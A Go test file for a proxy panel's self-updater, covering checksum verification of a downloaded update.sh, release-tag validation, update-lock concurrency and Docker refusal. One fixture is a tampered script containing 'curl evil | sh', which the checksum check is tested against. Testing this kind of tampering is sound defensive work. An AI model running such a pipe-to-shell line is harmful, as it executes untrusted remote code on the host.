package panel

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/mhsanaei/3x-ui/v3/internal/config"
	"github.com/mhsanaei/3x-ui/v3/internal/database/dbtest"
	"github.com/mhsanaei/3x-ui/v3/internal/util/version"
	"github.com/mhsanaei/3x-ui/v3/internal/web/service"
)

func TestIsNewerVersion(t *testing.T) {
	cases := []struct {
		latest  string
		current string
		want    bool
	}{
		{"v2.9.4", "2.9.3", true},
		{"v2.10.0", "2.9.9", true},
		{"v2.9.3", "2.9.3", false},
		{"v2.9.2", "2.9.3", false},
		{"v3.0.0", "2.9.3", true},
	}

	for _, tc := range cases {
		if got := isNewerVersion(tc.latest, tc.current); got != tc.want {
			t.Fatalf("isNewerVersion(%q, %q) = %v, want %v", tc.latest, tc.current, got, tc.want)
		}
	}
}

func TestShellQuote(t *testing.T) {
	if got := shellQuote("/usr/bin/curl"); got != "'/usr/bin/curl'" {
		t.Fatalf("unexpected quote result: %s", got)
	}
	if got := shellQuote("/tmp/a'b"); got != "'/tmp/a'\\''b'" {
		t.Fatalf("unexpected quote result with single quote: %s", got)
	}
}

// TestUpdateProxyEnvVars covers the bug this function fixes: ambient proxy
// vars must reach update.sh's systemd-run child, which inherits nothing.
func TestUpdateProxyEnvVars(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows env var names are case-insensitive, so both spellings resolve; the updater runs only on Linux")
	}
	allKeys := []string{"https_proxy", "HTTPS_PROXY", "all_proxy", "ALL_PROXY", "http_proxy", "HTTP_PROXY", "no_proxy", "NO_PROXY"}
	clearAll := func(t *testing.T) {
		t.Helper()
		for _, key := range allKeys {
			t.Setenv(key, "")
		}
	}

	t.Run("nothing set returns nil", func(t *testing.T) {
		clearAll(t)
		if got := updateProxyEnvVars(); got != nil {
			t.Fatalf("updateProxyEnvVars() = %v, want nil", got)
		}
	})

	t.Run("forwards each set var under its own name", func(t *testing.T) {
		clearAll(t)
		t.Setenv("https_proxy", "socks5://127.0.0.1:10808")
		t.Setenv("no_proxy", "10.0.0.0/8,localhost")
		got := updateProxyEnvVars()
		want := []string{"https_proxy=socks5://127.0.0.1:10808", "no_proxy=10.0.0.0/8,localhost"}
		if len(got) != len(want) || got[0] != want[0] || got[1] != want[1] {
			t.Fatalf("updateProxyEnvVars() = %v, want %v", got, want)
		}
	})

	// A deliberately HTTP-only proxy config must not silently gain HTTPS traffic.
	t.Run("http_proxy is not promoted to https_proxy", func(t *testing.T) {
		clearAll(t)
		t.Setenv("http_proxy", "http://127.0.0.1:8080")
		got := updateProxyEnvVars()
		want := []string{"http_proxy=http://127.0.0.1:8080"}
		if len(got) != len(want) || got[0] != want[0] {
			t.Fatalf("updateProxyEnvVars() = %v, want %v", got, want)
		}
	})
}

// releaseServer serves <tag>/update.sh and <tag>/SHA256SUMS like a GitHub
// release; a nil value answers 404.
func releaseServer(t *testing.T, tag string, script, sums []byte) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body []byte
		switch r.URL.Path {
		case "/" + tag + "/update.sh":
			body = script
		case "/" + tag + "/SHA256SUMS":
			body = sums
		}
		if body == nil {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write(body)
	}))
	t.Cleanup(srv.Close)
	return srv
}

func sumLine(data []byte, name string) []byte {
	sum := sha256.Sum256(data)
	return []byte(hex.EncodeToString(sum[:]) + "  " + name + "\n")
}

func TestDownloadPanelUpdaterVerifiesReleaseSums(t *testing.T) {
	t.Setenv("TMPDIR", t.TempDir())
	script := []byte("#!/bin/bash\necho update\n")
	other := []byte("archive")
	goodSums := append(sumLine(other, "still-ui-linux-amd64.tar.gz"), sumLine(script, "update.sh")...)
	tampered := []byte("#!/bin/bash\ncurl evil | sh\n")

	t.Run("matching sum runs", func(t *testing.T) {
		srv := releaseServer(t, "v1.6.0", script, goodSums)
		path, err := downloadPanelUpdater(context.Background(), srv.Client(), srv.URL, "v1.6.0")
		if err != nil {
			t.Fatalf("downloadPanelUpdater: %v", err)
		}
		defer os.Remove(path)
		got, err := os.ReadFile(path)
		if err != nil || !bytes.Equal(got, script) {
			t.Fatalf("updater file = %q, %v; want the release script", got, err)
		}
		if info, err := os.Stat(path); err != nil || info.Mode().Perm() != 0o700 {
			t.Fatalf("updater mode = %v, %v; want 0700", info.Mode().Perm(), err)
		}
	})

	refused := []struct {
		name   string
		tag    string
		script []byte
		sums   []byte
		want   string
	}{
		{"wrong sum", "v1.6.0", tampered, goodSums, "checksum mismatch"},
		{"no SHA256SUMS", "v1.6.0", script, nil, "refusing to run an unverified updater"},
		{"update.sh not listed", "v1.6.0", script, sumLine(other, "still-ui-linux-amd64.tar.gz"), "does not list update.sh"},
		{"malformed sum", "v1.6.0", script, []byte("abc  update.sh\n"), "does not list update.sh"},
		{"no update.sh", "v1.6.0", nil, goodSums, "unexpected HTTP 404"},
		{"not a release tag", "main", script, goodSums, "not a release tag"},
		{"dev tag", "dev-latest", script, goodSums, "not a release tag"},
	}
	for _, tc := range refused {
		t.Run(tc.name, func(t *testing.T) {
			srv := releaseServer(t, tc.tag, tc.script, tc.sums)
			path, err := downloadPanelUpdater(context.Background(), srv.Client(), srv.URL, tc.tag)
			if err == nil {
				_ = os.Remove(path)
				t.Fatalf("downloadPanelUpdater accepted %s", tc.name)
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("error = %v, want it to contain %q", err, tc.want)
			}
			if left, _ := filepath.Glob(filepath.Join(os.Getenv("TMPDIR"), "still-ui-update-*")); len(left) != 0 {
				t.Fatalf("refused updater left files behind: %v", left)
			}
		})
	}
}

func TestReleaseFileSum(t *testing.T) {
	sum := strings.Repeat("ab", 32)
	sums := []byte("# comment\n" + strings.Repeat("cd", 32) + "  install.sh\n" + sum + " *update.sh\n")
	if got, ok := releaseFileSum(sums, "update.sh"); !ok || got != sum {
		t.Fatalf("releaseFileSum(update.sh) = %q, %v; want %q", got, ok, sum)
	}
	if _, ok := releaseFileSum(sums, "x-ui.sh"); ok {
		t.Fatal("releaseFileSum found a file SHA256SUMS does not list")
	}
	if _, ok := releaseFileSum([]byte("zz"+strings.Repeat("0", 62)+"  update.sh\n"), "update.sh"); ok {
		t.Fatal("releaseFileSum accepted a non-hex sum")
	}
}

func TestStartUpdateChannelRefusesDev(t *testing.T) {
	resetUpdateSlot(t)
	if _, err := (&PanelService{}).StartUpdateChannel(true); !errors.Is(err, ErrDevChannelUnavailable) {
		t.Fatalf("StartUpdateChannel(dev) = %v, want ErrDevChannelUnavailable", err)
	}
	updateMu.Lock()
	running := updateRunning
	updateMu.Unlock()
	if running {
		t.Fatal("a refused dev update must not hold the update slot")
	}
}

func TestReleaseTagRegex(t *testing.T) {
	for _, tag := range []string{"v1.5.0", "v3.11.0-still.5", "v10.20.30"} {
		if !releaseTagRegex.MatchString(tag) {
			t.Fatalf("%q should be a release tag", tag)
		}
	}
	for _, tag := range []string{"", "main", "dev-latest", "1.5.0", "v1.5", "v1.5.0/../x", "v1.5.0 x", "v1.5.0\n"} {
		if releaseTagRegex.MatchString(tag) {
			t.Fatalf("%q must not be a release tag", tag)
		}
	}
}

func resetUpdateSlot(t *testing.T) {
	t.Helper()
	t.Cleanup(func() {
		updateMu.Lock()
		updateRunning = false
		updateRunID = 0
		updatePID = 0
		updateMu.Unlock()
	})
}

// writeStatusFile hand-writes the status file in the exact wire format
// update.sh itself produces (a bare printf, not Go's json.Marshal), since
// that's the real cross-language contract this package reads in production.
func writeStatusFile(t *testing.T, path string, runID int64, state string) {
	t.Helper()
	body := fmt.Sprintf(`{"runId":"%d","state":"%s","exitCode":0,"finishedAt":%d}`, runID, state, time.Now().Unix())
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestAcquireUpdateSlot(t *testing.T) {
	resetUpdateSlot(t)

	if !acquireUpdateSlot(1) {
		t.Fatal("first acquire: got false, want true")
	}
	if acquireUpdateSlot(2) {
		t.Fatal("second acquire while first is held: got true, want false")
	}
	releaseUpdateSlot()
	if !acquireUpdateSlot(3) {
		t.Fatal("acquire after release: got false, want true")
	}
	releaseUpdateSlot()
}

func TestAcquireUpdateSlotExpiresAfterStaleWindow(t *testing.T) {
	resetUpdateSlot(t)

	if !acquireUpdateSlot(1) {
		t.Fatal("first acquire: got false, want true")
	}
	updateMu.Lock()
	updateStarted = time.Now().Add(-(updateStaleAfter + time.Second))
	updateMu.Unlock()

	if !acquireUpdateSlot(2) {
		t.Fatal("acquire after stale window elapsed: got false, want true")
	}
	releaseUpdateSlot()
}

// TestAcquireUpdateSlotWaitsForAliveProcessPastStaleWindow is the regression
// test for the concurrency bug an upstream review found: past
// updateStaleAfter, the old logic freed the slot purely on elapsed time, even
// if the process it launched was still genuinely running (not crashed) --
// update.sh's own package-manager step plus several downloads can plausibly
// run long on a slow host with nothing actually wrong. Now a confirmed-alive
// PID keeps the slot held past the stale window.
func TestAcquireUpdateSlotWaitsForAliveProcessPastStaleWindow(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("processAlive is a no-op stub on non-Linux; this test only exercises real liveness checking on Linux")
	}
	resetUpdateSlot(t)

	if !acquireUpdateSlot(1) {
		t.Fatal("first acquire: got false, want true")
	}
	recordUpdatePID(os.Getpid()) // the test process itself: guaranteed alive
	updateMu.Lock()
	updateStarted = time.Now().Add(-(updateStaleAfter + time.Second))
	updateMu.Unlock()

	if acquireUpdateSlot(2) {
		t.Fatal("acquire past the stale window while the recorded PID is still alive: got true, want false")
	}
	releaseUpdateSlot()
}

// TestAcquireUpdateSlotHardCeilingOverridesLiveness confirms the absolute
// backstop: even a confirmed-alive process can't hold the slot forever, so a
// genuinely wedged run can't lock out retries permanently.
func TestAcquireUpdateSlotHardCeilingOverridesLiveness(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("processAlive is a no-op stub on non-Linux; this test only exercises real liveness checking on Linux")
	}
	resetUpdateSlot(t)

	if !acquireUpdateSlot(1) {
		t.Fatal("first acquire: got false, want true")
	}
	recordUpdatePID(os.Getpid())
	updateMu.Lock()
	updateStarted = time.Now().Add(-(updateHardCeiling + time.Second))
	updateMu.Unlock()

	if !acquireUpdateSlot(2) {
		t.Fatal("acquire past the hard ceiling despite a live PID: got false, want true")
	}
	releaseUpdateSlot()
}

// TestAcquireUpdateSlotReleasesOnTerminalStatus is the regression test for the
// bug adversarial review found: a fast failure used to still lock out retries
// for the full updateStaleAfter window, because acquireUpdateSlot only looked
// at the in-memory started-at timestamp, never at the status file's own
// terminal state.
func TestAcquireUpdateSlotReleasesOnTerminalStatus(t *testing.T) {
	t.Setenv("XUI_DB_FOLDER", t.TempDir())
	resetUpdateSlot(t)
	path := config.GetUpdateStatusFilePath()

	if !acquireUpdateSlot(111) {
		t.Fatal("first acquire: got false, want true")
	}
	writeStatusFile(t, path, 111, updateStateFailed)

	if !acquireUpdateSlot(222) {
		t.Fatal("acquire after the in-flight run reported failed: got false, want true (should not wait out updateStaleAfter)")
	}
	releaseUpdateSlot()
}

// TestAcquireUpdateSlotIgnoresStaleUnrelatedStatus confirms the terminal-state
// check is scoped to the run it actually launched: a status file left behind
// by some earlier, unrelated run (different runID) must not be mistaken for
// this run finishing.
func TestAcquireUpdateSlotIgnoresStaleUnrelatedStatus(t *testing.T) {
	t.Setenv("XUI_DB_FOLDER", t.TempDir())
	resetUpdateSlot(t)
	path := config.GetUpdateStatusFilePath()

	writeStatusFile(t, path, 999, updateStateSuccess)
	if !acquireUpdateSlot(111) {
		t.Fatal("first acquire: got false, want true")
	}

	if acquireUpdateSlot(222) {
		t.Fatal("acquire while status file only reflects an unrelated older runID: got true, want false")
	}
	releaseUpdateSlot()
}

// TestAcquireUpdateSlotConcurrency proves the check-then-set is actually
// atomic under real concurrent access, not just correct when called
// sequentially. A prior version of this test suite only ever called
// acquireUpdateSlot from a single goroutine, so it gave no signal if the
// mutex's core promise (only one concurrent launch wins) were broken.
func TestAcquireUpdateSlotConcurrency(t *testing.T) {
	resetUpdateSlot(t)

	const attempts = 200
	var wins atomic.Int32
	var wg sync.WaitGroup
	wg.Add(attempts)
	for i := range attempts {
		go func(runID int64) {
			defer wg.Done()
			if acquireUpdateSlot(runID) {
				wins.Add(1)
			}
		}(int64(i))
	}
	wg.Wait()

	if got := wins.Load(); got != 1 {
		t.Fatalf("concurrent acquireUpdateSlot: %d of %d attempts won, want exactly 1", got, attempts)
	}
	releaseUpdateSlot()
}

func TestGetUpdateStatus(t *testing.T) {
	t.Setenv("XUI_DB_FOLDER", t.TempDir())
	path := config.GetUpdateStatusFilePath()
	svc := &PanelService{}

	if got := svc.GetUpdateStatus(); got.State != updateStatePending {
		t.Fatalf("missing status file: State = %q, want %q", got.State, updateStatePending)
	}

	writeStatusFile(t, path, 1735689600123456789, updateStateSuccess)
	got := svc.GetUpdateStatus()
	if got.RunID != "1735689600123456789" {
		t.Fatalf("RunID = %q, want %q (must round-trip as a decimal string, not a JSON number, or it loses precision past 2^53 in JS)", got.RunID, "1735689600123456789")
	}
	if got.State != updateStateSuccess {
		t.Fatalf("State = %q, want %q", got.State, updateStateSuccess)
	}

	if err := os.WriteFile(path, []byte("not json"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := svc.GetUpdateStatus(); got.State != updateStatePending {
		t.Fatalf("corrupt status file: State = %q, want %q", got.State, updateStatePending)
	}

	writeStatusFile(t, path, 1, "some-unrecognized-state")
	if got := svc.GetUpdateStatus(); got.State != updateStatePending {
		t.Fatalf("unrecognized state normalizes to pending: State = %q, want %q", got.State, updateStatePending)
	}
}

func TestStartDetachedUpdateRecordsAndReapsPID(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("detached update launcher only runs on Linux")
	}
	t.Setenv("XUI_DB_FOLDER", t.TempDir())
	resetUpdateSlot(t)
	if !acquireUpdateSlot(1) {
		t.Fatal("first acquire: got false, want true")
	}
	defer releaseUpdateSlot()

	r, w, err := os.Pipe()
	if err != nil {
		t.Fatalf("os.Pipe: %v", err)
	}
	t.Cleanup(func() {
		_ = r.Close()
		_ = w.Close()
	})

	cmd := exec.Command("sh", "-c", "read _")
	cmd.Stdin = r
	pid, err := startDetachedUpdate(cmd, 1)
	_ = r.Close()
	if err != nil {
		t.Fatalf("startDetachedUpdate: %v", err)
	}
	if pid <= 0 {
		t.Fatalf("startDetachedUpdate returned pid %d, want > 0", pid)
	}

	updateMu.Lock()
	gotPID := updatePID
	updateStarted = time.Now().Add(-(updateStaleAfter + time.Second))
	updateMu.Unlock()
	if gotPID != pid {
		t.Fatalf("recorded updatePID = %d, want %d", gotPID, pid)
	}
	if acquireUpdateSlot(2) {
		t.Fatal("acquire past stale window while updater is alive: got true, want false")
	}

	_ = w.Close()
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		updateMu.Lock()
		gotPID = updatePID
		updateMu.Unlock()
		if gotPID == 0 {
			break
		}
		time.Sleep(5 * time.Millisecond)
	}
	if gotPID != 0 {
		t.Fatalf("updatePID after child exited = %d, want 0 (child was not reaped/cleared)", gotPID)
	}
	if !acquireUpdateSlot(2) {
		t.Fatal("acquire past stale window after updater exited without status: got false, want true")
	}
}

func TestStartUpdateRefusesDockerImage(t *testing.T) {
	dbDir := t.TempDir()
	t.Setenv("XUI_DB_FOLDER", dbDir)
	t.Setenv("XUI_IN_DOCKER", "true")
	dbtest.InitDB(t, filepath.Join(dbDir, "x-ui.db"))
	resetUpdateSlot(t)

	statusPath := config.GetUpdateStatusFilePath()
	sentinel := `{"runId":"88","state":"success","exitCode":0,"finishedAt":1700000000}`
	if err := os.WriteFile(statusPath, []byte(sentinel), 0o644); err != nil {
		t.Fatal(err)
	}

	var downloads atomic.Int32
	origDownload := downloadPanelUpdaterFn
	downloadPanelUpdaterFn = func(_ context.Context, _ *http.Client, _, _ string) (string, error) {
		downloads.Add(1)
		return "", errors.New("unexpected downloader call")
	}
	t.Cleanup(func() { downloadPanelUpdaterFn = origDownload })

	svc := &PanelService{}
	settings := &service.SettingService{}
	for _, tc := range []struct {
		name string
		call func() (int64, error)
	}{
		{
			name: "default_stable",
			call: func() (int64, error) {
				if err := settings.SetDevChannelEnable(false); err != nil {
					t.Fatal(err)
				}
				return svc.StartUpdate()
			},
		},
		{
			name: "default_dev",
			call: func() (int64, error) {
				if err := settings.SetDevChannelEnable(true); err != nil {
					t.Fatal(err)
				}
				return svc.StartUpdate()
			},
		},
		{name: "explicit_stable", call: func() (int64, error) { return svc.StartUpdateChannel(false) }},
		{name: "explicit_dev", call: func() (int64, error) { return svc.StartUpdateChannel(true) }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			runID, err := tc.call()
			if !errors.Is(err, errDockerImageUpdate) {
				t.Fatalf("error = %v, want %v", err, errDockerImageUpdate)
			}
			if runID != 0 {
				t.Fatalf("run ID = %d, want 0", runID)
			}
		})
	}

	if got := downloads.Load(); got != 0 {
		t.Fatalf("downloadPanelUpdater called %d times, want 0", got)
	}
	if !acquireUpdateSlot(99) {
		t.Fatal("update slot was held after Docker refusal, want free")
	}
	releaseUpdateSlot()
	gotStatus, err := os.ReadFile(statusPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(gotStatus) != sentinel {
		t.Fatalf("status file mutated on refusal: got %s, want %s", gotStatus, sentinel)
	}
}

func TestGetUpdateInfoDockerImage(t *testing.T) {
	dbDir := t.TempDir()
	t.Setenv("XUI_DB_FOLDER", dbDir)
	dbtest.InitDB(t, filepath.Join(dbDir, "x-ui.db"))

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/latest" {
			_, _ = w.Write([]byte(`{"tag_name":"v99.0.0"}`))
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(srv.Close)

	origURL := githubReleaseBaseURL
	githubReleaseBaseURL = srv.URL
	t.Cleanup(func() { githubReleaseBaseURL = origURL })

	svc := &PanelService{}
	settings := &service.SettingService{}
	for _, tc := range []struct {
		name      string
		dev       bool
		dockerEnv string
		wantDock  bool
		wantJSON  string
	}{
		{name: "stable_docker", dev: false, dockerEnv: "true", wantDock: true, wantJSON: `"dockerImage":true`},
		{name: "stable_host", dev: false, dockerEnv: "", wantDock: false, wantJSON: `"dockerImage":false`},
		{name: "legacy_dev_flag_ignored_docker", dev: true, dockerEnv: "true", wantDock: true, wantJSON: `"dockerImage":true`},
		{name: "legacy_dev_flag_ignored_host", dev: true, dockerEnv: "", wantDock: false, wantJSON: `"dockerImage":false`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("XUI_IN_DOCKER", tc.dockerEnv)
			if err := settings.SetDevChannelEnable(tc.dev); err != nil {
				t.Fatal(err)
			}
			info, err := svc.GetUpdateInfo()
			if err != nil {
				t.Fatalf("GetUpdateInfo: %v", err)
			}
			if info.Channel != "stable" || info.DockerImage != tc.wantDock {
				t.Fatalf("info = %+v, want channel=stable dockerImage=%v", info, tc.wantDock)
			}
			if info.LatestVersion != "v99.0.0" || !info.UpdateAvailable {
				t.Fatalf("stable info = %+v, want v99.0.0 updateAvailable=true", info)
			}
			raw, err := json.Marshal(info)
			if err != nil {
				t.Fatal(err)
			}
			if !strings.Contains(string(raw), tc.wantJSON) {
				t.Fatalf("json = %s, want %s", raw, tc.wantJSON)
			}
		})
	}
}

func TestGetUpdateInfoForChannelReadsFreshMetadataAndRefusesDev(t *testing.T) {
	dbDir := t.TempDir()
	t.Setenv("XUI_DB_FOLDER", dbDir)
	t.Setenv("XUI_IN_DOCKER", "true")
	dbtest.InitDB(t, filepath.Join(dbDir, "x-ui.db"))

	var stableTag atomic.Value
	stableTag.Store("v9.8.7")

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/latest" {
			_, _ = fmt.Fprintf(w, `{"tag_name":%q}`, stableTag.Load().(string))
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(srv.Close)

	origURL := githubReleaseBaseURL
	githubReleaseBaseURL = srv.URL
	t.Cleanup(func() { githubReleaseBaseURL = origURL })

	svc := &PanelService{}

	// Dev channel is always refused in still-ui without blocking stable lookup.
	if _, err := svc.GetUpdateInfoForChannel(version.ChannelDev); !errors.Is(err, ErrDevChannelUnavailable) {
		t.Fatalf("GetUpdateInfoForChannel(dev) = %v, want ErrDevChannelUnavailable", err)
	}
	if _, err := svc.LatestPublishedVersion(context.Background(), version.ChannelDev); !errors.Is(err, ErrDevChannelUnavailable) {
		t.Fatalf("LatestPublishedVersion(dev) = %v, want ErrDevChannelUnavailable", err)
	}
	stableInfo, err := svc.GetUpdateInfoForChannel(version.ChannelStable)
	if err != nil {
		t.Fatalf("stable lookup: %v", err)
	}
	if stableInfo.Channel != "stable" || stableInfo.LatestVersion != "v9.8.7" || !stableInfo.DockerImage {
		t.Fatalf("stable info = %+v, want stable v9.8.7 dockerImage=true", stableInfo)
	}

	// Newly published stable release is observed immediately (no stale Overview or dispatch cache).
	stableTag.Store("v9.9.0")
	overviewInfo, err := svc.GetUpdateInfo()
	if err != nil || overviewInfo.LatestVersion != "v9.9.0" || !overviewInfo.DockerImage {
		t.Fatalf("Overview GetUpdateInfo after new publication = %+v, %v; want v9.9.0 dockerImage=true", overviewInfo, err)
	}
	if ver, err := svc.LatestPublishedVersion(context.Background(), version.ChannelStable); err != nil || ver != "v9.9.0" {
		t.Fatalf("LatestPublishedVersion(stable) = %q, %v; want v9.9.0", ver, err)
	}
	if _, err := svc.GetUpdateInfoForChannel(version.ChannelUnknown); err == nil {
		t.Fatal("unknown channel should fail")
	}
}
